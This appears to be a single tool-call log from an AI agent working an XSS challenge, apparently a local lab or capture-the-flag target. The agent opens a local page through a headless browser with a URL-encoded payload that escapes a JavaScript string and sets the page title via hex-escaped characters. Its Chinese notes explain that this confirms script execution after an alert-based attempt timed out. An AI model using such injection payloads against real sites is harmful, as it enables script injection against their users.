# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 确认浏览器内JS实际执行并将title设为XSS；失败则改用wait+eval重试","directly_call_identifier":"verify_alert_text_hook","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32881/page?name=%5C%22%3Bdocument.title%3D%60%5Cx58%5Cx53%5Cx53%60%3B%2F%2F"},"identifier":"verify_alert_text_hook","next_movements":[{"content":"用非阻塞title-setting payload确认浏览器内JS执行，alert版本超时已作为弹窗阻塞证据","id":"verify_alert_dialog_text","op":"doing"}]}
```

